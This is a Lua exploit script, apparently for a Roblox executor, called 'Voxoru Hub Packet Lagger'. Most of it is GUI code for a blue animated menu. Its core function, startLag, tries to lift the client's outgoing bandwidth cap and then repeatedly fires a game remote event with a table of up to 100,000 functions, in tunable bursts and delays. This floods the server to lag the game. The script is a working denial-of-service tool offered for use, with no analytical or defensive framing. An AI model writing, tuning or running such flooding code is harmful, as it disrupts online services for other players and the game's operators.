-- Voxoru Hub | Packet Lagger UI (Blue Wave Edition)
local P,U,R,T,RS,H,NC=game:GetService("Players"),game:GetService("UserInputService"),game:GetService("RunService"),game:GetService("TweenService"),game:GetService("ReplicatedStorage"),game:GetService("HttpService"),game:GetService("NetworkClient")
local p,pg=P.LocalPlayer,P.LocalPlayer:WaitForChild("PlayerGui")

_G.VoxoruHubGen=(_G.VoxoruHubGen or 0)+1
local GEN=_G.VoxoruHubGen
if _G.VoxoruHubCleanup then pcall(_G.VoxoruHubCleanup) end
if pg:FindFirstChild("PacketLaggerDelta")then pg.PacketLaggerDelta:Destroy()end

local g=Instance.new("ScreenGui");g.Name="PacketLaggerDelta";g.ResetOnSpawn=false;g.IgnoreGuiInset=true;g.DisplayOrder=999999;g.Parent=pg

local C={
	B=Color3.fromRGB(78,168,255),
	BM=Color3.fromRGB(36,92,168),
	BD=Color3.fromRGB(16,34,68),
	BG=Color3.fromRGB(7,14,28),
	BC=Color3.fromRGB(10,20,42),
	BI=Color3.fromRGB(7,14,30),
	FC=Color3.fromRGB(58,128,215),
	FI=Color3.fromRGB(48,96,168),
	TM=Color3.fromRGB(238,245,255),
	TD=Color3.fromRGB(154,182,224),
	AD=Color3.fromRGB(12,32,68),
	DD=Color3.fromRGB(58,14,24),
	DR=Color3.fromRGB(255,72,96)
}
local FR=Font.fromEnum(Enum.Font.Gotham);FR.Weight=Enum.FontWeight.Regular
local FM=Font.fromEnum(Enum.Font.Gotham);FM.Weight=Enum.FontWeight.Medium
local F="voxoru_packet_lagger.json"
local cfg={Key="R",Power=20000,Burst=3,Delay=0.01}
pcall(function()if isfile and readfile and isfile(F)then local d=H:JSONDecode(readfile(F));if type(d)=="table"then for k,v in pairs(d)do if cfg[k]~=nil then cfg[k]=v end end end end end)
local function save()pcall(function()if writefile then writefile(F,H:JSONEncode(cfg))end end)end

local conns={}
local function tr(c)table.insert(conns,c);return c end
local function mk(cl,par,pr)local o=Instance.new(cl);for k,v in pairs(pr or{})do o[k]=v end;o.Parent=par;return o end
local function rnd(o,r)return mk("UICorner",o,{CornerRadius=UDim.new(0,r)})end
local function str(o,c,t,trp)return mk("UIStroke",o,{Color=c,Thickness=t or 1,Transparency=trp or 0,ApplyStrokeMode=Enum.ApplyStrokeMode.Border})end
local function lbl(par,pr)pr.BackgroundTransparency=1;pr.ZIndex=pr.ZIndex or 6;return mk("TextLabel",par,pr)end

local ev do local ok,n=pcall(function()local pk=RS:WaitForChild("Packages",5);return pk and pk:WaitForChild("Net",5)end);if ok and n then ev=n:GetChildren()[6]end end
local st={run=false,th=nil,pwr=cfg.Power,bst=cfg.Burst,dly=cfg.Delay,pay=nil}

local function rebuildPayload()st.pay=table.create(st.pwr,function()end)end
local function setPwr(v)local n=math.clamp(math.floor(tonumber(v)or 0),100,100000);st.pwr,cfg.Power=n,n;rebuildPayload();save();return n end
local function setBst(v)local n=math.clamp(math.floor(tonumber(v)or 0),1,25);st.bst,cfg.Burst=n,n;save();return n end
local function setDly(v)local n=math.clamp(math.floor((tonumber(v)or 0)*1000+0.5)/1000,0.005,1);st.dly,cfg.Delay=n,n;save();return n end

setPwr(cfg.Power);setBst(cfg.Burst);setDly(cfg.Delay)

local function startLag()
	if st.run or _G.VoxoruHubGen~=GEN then return end
	if not ev then
		local ok,n=pcall(function()local pk=RS:FindFirstChild("Packages");return pk and pk:FindFirstChild("Net")end)
		if ok and n then ev=n:GetChildren()[6] end
		if not ev then return end
	end
	st.run=true
	if not st.pay then rebuildPayload() end
	pcall(function()if NC and NC.SetOutgoingKBPSLimit then NC:SetOutgoingKBPSLimit(math.huge)end end)
	st.th=task.spawn(function()
		while st.run and _G.VoxoruHubGen==GEN do
			local burst=st.bst
			local payload=st.pay
			for _=1,burst do
				if not st.run or _G.VoxoruHubGen~=GEN then break end
				pcall(function()if ev and st.run then ev:FireServer(payload)end end)
			end
			task.wait(st.dly)
		end
	end)
end

local function stopLag()
	st.run=false
	if st.th then pcall(task.cancel,st.th);st.th=nil end
	pcall(function()if NC and NC.SetOutgoingKBPSLimit then NC:SetOutgoingKBPSLimit(0)end end)
end

local la=mk("TextButton",g,{Name="Launcher",Size=UDim2.fromOffset(212,50),Position=UDim2.new(0.5,0,0,22),AnchorPoint=Vector2.new(0.5,0),BackgroundColor3=C.BG,BackgroundTransparency=0.08,Text="",AutoButtonColor=false,FontFace=FR,ZIndex=20});rnd(la,13);str(la,C.B,1.8,0.15)
lbl(la,{Position=UDim2.fromOffset(10,3),Size=UDim2.fromOffset(28,44),Text="V",TextSize=26,TextColor3=C.B,FontFace=FM,ZIndex=21})
lbl(la,{Position=UDim2.fromOffset(42,7),Size=UDim2.new(1,-50,0,18),Text='Voxoru <font color="#54aeff">Hub</font>',RichText=true,TextSize=15,TextColor3=C.TM,TextXAlignment=0,FontFace=FM,ZIndex=21})
lbl(la,{Position=UDim2.fromOffset(42,25),Size=UDim2.new(1,-50,0,15),Text="Packet Lagger",TextSize=11,TextColor3=C.TD,TextXAlignment=0,FontFace=FR,ZIndex=21})

local WW,WH_CLOSED,WH_OPEN=470,320,420
local gl=mk("Frame",g,{Name="MenuGlow",Size=UDim2.fromOffset(WW+28,WH_CLOSED+28),Position=UDim2.fromScale(0.5,0.5),AnchorPoint=Vector2.new(0.5,0.5),BackgroundColor3=C.BM,BackgroundTransparency=0.86,BorderSizePixel=0,Visible=false,ZIndex=1});rnd(gl,28);str(gl,C.B,9,0.78)
local mn=mk("Frame",g,{Name="MainMenu",Size=UDim2.fromOffset(WW,WH_CLOSED),Position=UDim2.fromScale(0.5,0.5),AnchorPoint=Vector2.new(0.5,0.5),BackgroundColor3=C.BG,BackgroundTransparency=0.14,BorderSizePixel=0,Visible=false,ClipsDescendants=true,ZIndex=2});rnd(mn,20)
local ms=str(mn,C.B,2.2,0.12)
local borderGrad=mk("UIGradient",ms,{Color=ColorSequence.new({
	ColorSequenceKeypoint.new(0,Color3.fromRGB(115,190,255)),
	ColorSequenceKeypoint.new(0.45,Color3.fromRGB(36,92,168)),
	ColorSequenceKeypoint.new(1,Color3.fromRGB(130,202,255))
}),Rotation=25})

-- Slowly shifting wave layers inside the menu background
local waveLayer1=mk("Frame",mn,{Name="WaveLayer1",Size=UDim2.new(1.6,0,1.6,0),Position=UDim2.fromScale(0.5,0.5),AnchorPoint=Vector2.new(0.5,0.5),BackgroundColor3=Color3.fromRGB(28,88,176),BackgroundTransparency=0.68,BorderSizePixel=0,ZIndex=2})
local waveGrad1=mk("UIGradient",waveLayer1,{
	Color=ColorSequence.new({
		ColorSequenceKeypoint.new(0,Color3.fromRGB(8,18,40)),
		ColorSequenceKeypoint.new(0.32,Color3.fromRGB(26,92,188)),
		ColorSequenceKeypoint.new(0.55,Color3.fromRGB(78,168,255)),
		ColorSequenceKeypoint.new(0.78,Color3.fromRGB(16,44,96)),
		ColorSequenceKeypoint.new(1,Color3.fromRGB(8,18,40))
	}),
	Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,0.85),
		NumberSequenceKeypoint.new(0.35,0.35),
		NumberSequenceKeypoint.new(0.55,0.12),
		NumberSequenceKeypoint.new(0.8,0.55),
		NumberSequenceKeypoint.new(1,0.85)
	}),
	Rotation=-28
})

local waveLayer2=mk("Frame",mn,{Name="WaveLayer2",Size=UDim2.new(1.7,0,1.7,0),Position=UDim2.fromScale(0.5,0.5),AnchorPoint=Vector2.new(0.5,0.5),BackgroundColor3=Color3.fromRGB(58,145,245),BackgroundTransparency=0.76,BorderSizePixel=0,ZIndex=3})
local waveGrad2=mk("UIGradient",waveLayer2,{
	Color=ColorSequence.new({
		ColorSequenceKeypoint.new(0,Color3.fromRGB(10,22,48)),
		ColorSequenceKeypoint.new(0.25,Color3.fromRGB(18,58,124)),
		ColorSequenceKeypoint.new(0.5,Color3.fromRGB(108,188,255)),
		ColorSequenceKeypoint.new(0.75,Color3.fromRGB(22,74,154)),
		ColorSequenceKeypoint.new(1,Color3.fromRGB(10,22,48))
	}),
	Transparency=NumberSequence.new({
		NumberSequenceKeypoint.new(0,0.9),
		NumberSequenceKeypoint.new(0.4,0.48),
		NumberSequenceKeypoint.new(0.5,0.22),
		NumberSequenceKeypoint.new(0.65,0.52),
		NumberSequenceKeypoint.new(1,0.9)
	}),
	Rotation=22
})

local msc,gsc=mk("UIScale",mn,{Scale=1}),mk("UIScale",gl,{Scale=1})
local function fit()local cam=workspace.CurrentCamera;local vp=cam and cam.ViewportSize or Vector2.new(1280,720);local s=math.clamp(math.min((vp.X-24)/WW,(vp.Y-24)/WH_OPEN),0.45,1.15);msc.Scale,gsc.Scale=s,s end
fit();if workspace.CurrentCamera then tr(workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(fit))end

local animT=0
tr(R.RenderStepped:Connect(function(dt)
	if _G.VoxoruHubGen~=GEN then return end
	if mn.Visible then
		animT+=dt*0.32
		gl.Visible=true
		gl.Position=mn.Position
		gl.Size=UDim2.fromOffset(mn.AbsoluteSize.X/msc.Scale+28,mn.AbsoluteSize.Y/msc.Scale+28)
		gl.BackgroundTransparency=0.84+math.sin(animT*1.4)*0.04

		waveGrad1.Offset=Vector2.new(math.sin(animT)*0.32,math.cos(animT*0.75)*0.18)
		waveGrad1.Rotation=-28+math.sin(animT*0.5)*7

		waveGrad2.Offset=Vector2.new(math.cos(animT*0.85)*-0.28,math.sin(animT*0.6)*0.22)
		waveGrad2.Rotation=22+math.cos(animT*0.45)*8

		borderGrad.Rotation=(25+animT*14)%360
	else
		gl.Visible=false
	end
end))

local tb=mk("Frame",mn,{Name="TopBar",Size=UDim2.new(1,0,0,58),BackgroundTransparency=1,ZIndex=5})
local vb=mk("Frame",tb,{BackgroundTransparency=1,Position=UDim2.fromOffset(18,11),Size=UDim2.fromOffset(38,36),ZIndex=6})
mk("Frame",vb,{Size=UDim2.fromOffset(8,36),Position=UDim2.fromOffset(8,0),Rotation=-26,BackgroundColor3=C.B,BorderSizePixel=0,ZIndex=6})
mk("Frame",vb,{Size=UDim2.fromOffset(8,36),Position=UDim2.fromOffset(21,0),Rotation=26,BackgroundColor3=C.BM,BorderSizePixel=0,ZIndex=6})
lbl(tb,{Position=UDim2.fromOffset(62,15),Size=UDim2.new(1,-150,0,28),Text='Voxoru <font color="#54aeff">Hub</font>',RichText=true,TextSize=22,TextColor3=C.TM,TextXAlignment=0,FontFace=FM})
local minB=mk("TextButton",tb,{Size=UDim2.fromOffset(32,28),Position=UDim2.new(1,-76,0,15),BackgroundTransparency=1,Text="—",TextSize=15,TextColor3=C.TM,FontFace=FR,AutoButtonColor=false,ZIndex=8})
local clsB=mk("TextButton",tb,{Size=UDim2.fromOffset(32,28),Position=UDim2.new(1,-42,0,15),BackgroundTransparency=1,Text="×",TextSize=21,TextColor3=C.TM,FontFace=FR,AutoButtonColor=false,ZIndex=8})
mk("Frame",mn,{Size=UDim2.new(1,-36,0,1),Position=UDim2.fromOffset(18,58),BackgroundColor3=C.B,BackgroundTransparency=0.68,BorderSizePixel=0,ZIndex=5})

local bd=mk("Frame",mn,{Position=UDim2.fromOffset(18,68),Size=UDim2.new(1,-36,1,-124),BackgroundTransparency=1,ZIndex=4})
mk("UIListLayout",bd,{Padding=UDim.new(0,9),SortOrder=2})

local function rowCard(lo,h,ic,ti,hasBox)
	local c=mk("Frame",bd,{LayoutOrder=lo,Size=UDim2.new(1,0,0,h),BackgroundColor3=C.BC,BackgroundTransparency=0.42,BorderSizePixel=0,ClipsDescendants=true,ZIndex=5});rnd(c,11);str(c,C.FC,1,0.35)
	lbl(c,{Position=UDim2.fromOffset(14,9),Size=UDim2.fromOffset(24,24),Text=ic,TextSize=18,TextColor3=C.B,FontFace=FR})
	lbl(c,{Position=UDim2.fromOffset(45,10),Size=UDim2.new(1,hasBox and -195 or -80,0,22),Text=ti,TextSize=15,TextColor3=C.TM,TextXAlignment=0,FontFace=FM})
	return c
end

local function rightNumBox(par,pos,sz,init,up,dn,cm)
	local f=mk("Frame",par,{Position=pos,Size=sz,BackgroundColor3=C.BI,BackgroundTransparency=0.45,BorderSizePixel=0,ZIndex=7});rnd(f,6);str(f,C.FI,1,0.35)
	local inp=mk("TextBox",f,{BackgroundTransparency=1,Position=UDim2.fromOffset(6,0),Size=UDim2.new(1,-24,1,0),Text=init,TextSize=13,TextColor3=C.TM,TextXAlignment=2,FontFace=FR,ClearTextOnFocus=false,ZIndex=8})
	local uB=mk("TextButton",f,{BackgroundTransparency=1,Position=UDim2.new(1,-19,0,1),Size=UDim2.fromOffset(17,13),Text="∧",TextSize=9,TextColor3=C.TD,FontFace=FR,AutoButtonColor=false,ZIndex=8})
	local dB=mk("TextButton",f,{BackgroundTransparency=1,Position=UDim2.new(1,-19,0,14),Size=UDim2.fromOffset(17,13),Text="∨",TextSize=9,TextColor3=C.TD,FontFace=FR,AutoButtonColor=false,ZIndex=8})
	tr(uB.Activated:Connect(function()inp.Text=tostring(up())end))
	tr(dB.Activated:Connect(function()inp.Text=tostring(dn())end))
	tr(inp.FocusLost:Connect(function()inp.Text=tostring(cm(inp.Text))end))
	return inp
end

local CLOSED_H,OPEN_H=42,142
local setCard=rowCard(1,CLOSED_H,"⚙","Settings",false)
local setBtn=mk("TextButton",setCard,{Size=UDim2.new(1,0,0,CLOSED_H),Position=UDim2.fromOffset(0,0),BackgroundTransparency=1,Text="",AutoButtonColor=false,ZIndex=7})
local chev=lbl(setCard,{Position=UDim2.new(1,-34,0,9),Size=UDim2.fromOffset(20,24),Text=">",TextSize=16,TextColor3=C.TM,FontFace=FM,ZIndex=8})

local subHolder=mk("Frame",setCard,{Position=UDim2.fromOffset(0,CLOSED_H),Size=UDim2.new(1,0,0,0),BackgroundTransparency=1,ClipsDescendants=true,ZIndex=6})
local burstRow=mk("Frame",subHolder,{Position=UDim2.fromOffset(12,4),Size=UDim2.new(1,-24,0,42),BackgroundColor3=C.BI,BackgroundTransparency=0.38,BorderSizePixel=0,ZIndex=6});rnd(burstRow,8);str(burstRow,C.FI,1,0.35)
lbl(burstRow,{Position=UDim2.fromOffset(10,10),Size=UDim2.fromOffset(22,22),Text="✺",TextSize=15,TextColor3=C.B,FontFace=FR,ZIndex=7})
lbl(burstRow,{Position=UDim2.fromOffset(36,11),Size=UDim2.new(0.5,-36,0,20),Text="Burst",TextSize=14,TextColor3=C.TM,TextXAlignment=0,FontFace=FM,ZIndex=7})
rightNumBox(burstRow,UDim2.new(1,-142,0,7),UDim2.fromOffset(132,28),tostring(st.bst),function()return setBst(st.bst+1)end,function()return setBst(st.bst-1)end,setBst)

local delayRow=mk("Frame",subHolder,{Position=UDim2.fromOffset(12,50),Size=UDim2.new(1,-24,0,42),BackgroundColor3=C.BI,BackgroundTransparency=0.38,BorderSizePixel=0,ZIndex=6});rnd(delayRow,8);str(delayRow,C.FI,1,0.35)
lbl(delayRow,{Position=UDim2.fromOffset(10,10),Size=UDim2.fromOffset(22,22),Text="🕒",TextSize=15,TextColor3=C.B,FontFace=FR,ZIndex=7})
lbl(delayRow,{Position=UDim2.fromOffset(36,11),Size=UDim2.new(0.5,-36,0,20),Text="Delay",TextSize=14,TextColor3=C.TM,TextXAlignment=0,FontFace=FM,ZIndex=7})
rightNumBox(delayRow,UDim2.new(1,-142,0,7),UDim2.fromOffset(132,28),tostring(st.dly),function()return setDly(st.dly+0.005)end,function()return setDly(st.dly-0.005)end,setDly)

local pwrCard=rowCard(2,42,"⚡","Power",true)
rightNumBox(pwrCard,UDim2.new(1,-154,0,7),UDim2.fromOffset(140,28),tostring(st.pwr),function()return setPwr(st.pwr+1000)end,function()return setPwr(st.pwr-1000)end,setPwr)

local keyCard=rowCard(3,42,"⌨","Activate Key",true)
local ck,waitK=Enum.KeyCode[cfg.Key]or Enum.KeyCode.R,false
local kB=mk("TextButton",keyCard,{Position=UDim2.new(1,-154,0,7),Size=UDim2.fromOffset(100,28),BackgroundColor3=C.BI,BackgroundTransparency=0.45,Text=ck.Name,TextSize=12,TextColor3=C.TM,FontFace=FR,AutoButtonColor=false,ZIndex=7});rnd(kB,6);str(kB,C.FI,1,0.35)
local eB=mk("TextButton",keyCard,{Position=UDim2.new(1,-46,0,7),Size=UDim2.fromOffset(32,28),BackgroundColor3=C.BI,BackgroundTransparency=0.45,Text="✎",TextSize=14,TextColor3=C.TM,FontFace=FR,AutoButtonColor=false,ZIndex=7});rnd(eB,6);str(eB,C.FI,1,0.35)
local function capK()waitK=true;kB.Text="...";kB.TextColor3=C.B end
tr(kB.Activated:Connect(capK));tr(eB.Activated:Connect(capK))

local act=mk("TextButton",mn,{Name="ActivateBtn",Size=UDim2.new(1,-36,0,40),Position=UDim2.new(0,18,1,-50),BackgroundColor3=C.AD,BackgroundTransparency=0.22,Text="Activate",TextSize=15,TextColor3=C.TM,FontFace=FM,AutoButtonColor=false,ZIndex=7});rnd(act,9);local actS=str(act,C.B,1.3,0.22)

local settingsOpen=false
local ti=TweenInfo.new(0.22,Enum.EasingStyle.Quad,Enum.EasingDirection.Out)
local function toggleSettings()
	settingsOpen=not settingsOpen
	chev.Text=settingsOpen and "∧" or ">"
	T:Create(setCard,ti,{Size=UDim2.new(1,0,0,settingsOpen and OPEN_H or CLOSED_H)}):Play()
	T:Create(subHolder,ti,{Size=UDim2.new(1,0,0,settingsOpen and (OPEN_H-CLOSED_H) or 0)}):Play()
	if mn.Visible then
		T:Create(mn,ti,{Size=UDim2.fromOffset(WW,settingsOpen and WH_OPEN or WH_CLOSED)}):Play()
	end
end
tr(setBtn.Activated:Connect(toggleSettings))

local function isBtn(o,r)while o and o~=r do if o:IsA("GuiButton")or o:IsA("TextBox")then return true end;o=o.Parent end;return false end
local function drag(tg,hd,clk,all)local ai,mv,sp,tp=nil,false,Vector2.zero,tg.Position
	tr(hd.InputBegan:Connect(function(inp)if ai then return end;if inp.UserInputType==Enum.UserInputType.MouseButton1 or inp.UserInputType==Enum.UserInputType.Touch then
		if not all then for _,o in ipairs(pg:GetGuiObjectsAtPosition(inp.Position.X,inp.Position.Y))do if isBtn(o,tg)then return end end end
		ai,mv,sp,tp=inp,false,inp.Position,tg.Position end end))
	tr(U.InputChanged:Connect(function(inp)if ai and inp==ai and(inp.UserInputType==Enum.UserInputType.MouseMovement or inp.UserInputType==Enum.UserInputType.Touch)then
		local d=inp.Position-sp;if d.Magnitude>5 then mv=true end;local sc=tg==mn and msc.Scale or 1
		tg.Position=UDim2.new(tp.X.Scale,tp.X.Offset+d.X/sc,tp.Y.Scale,tp.Y.Offset+d.Y/sc)end end))
	tr(U.InputEnded:Connect(function(inp)if ai and inp==ai then local wc=not mv;ai=nil;if wc and clk then clk()end end end))
end

local op=false
local function openM()
	if op then return end;op=true
	local targetH=settingsOpen and WH_OPEN or WH_CLOSED
	la.Visible,mn.Visible,gl.Visible=false,true,true
	mn.Size=UDim2.fromOffset(WW-50,targetH-36)
	T:Create(mn,TweenInfo.new(0.2,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(WW,targetH)}):Play()
end
local function hideM()op=false;mn.Visible,gl.Visible,la.Visible=false,false,true end
drag(la,la,openM,true);drag(mn,mn,nil,false);tr(clsB.Activated:Connect(hideM));tr(minB.Activated:Connect(hideM))

local on=false
local function setOn(v)
	on=v
	if on then
		act.Text,act.BackgroundColor3,act.TextColor3,actS.Color="Deactivate",C.DD,C.DR,C.DR
		startLag()
	else
		act.Text,act.BackgroundColor3,act.TextColor3,actS.Color="Activate",C.AD,C.TM,C.B
		stopLag()
	end
end

tr(U.InputBegan:Connect(function(inp,pr)if _G.VoxoruHubGen~=GEN then return end
	if waitK then if inp.UserInputType==Enum.UserInputType.Keyboard and inp.KeyCode~=Enum.KeyCode.Unknown then ck=inp.KeyCode;cfg.Key=ck.Name;kB.Text=ck.Name;kB.TextColor3=C.TM;waitK=false;save()end;return end
	if not pr and inp.KeyCode==ck then setOn(not on)end end))

tr(act.Activated:Connect(function()setOn(not on)end))

_G.VoxoruHubCleanup=function()
	stopLag()
	for _,c in ipairs(conns)do pcall(function()c:Disconnect()end)end
	conns={}
	if g and g.Parent then pcall(function()g:Destroy()end)end
end

print("Voxoru Hub successfully loaded")
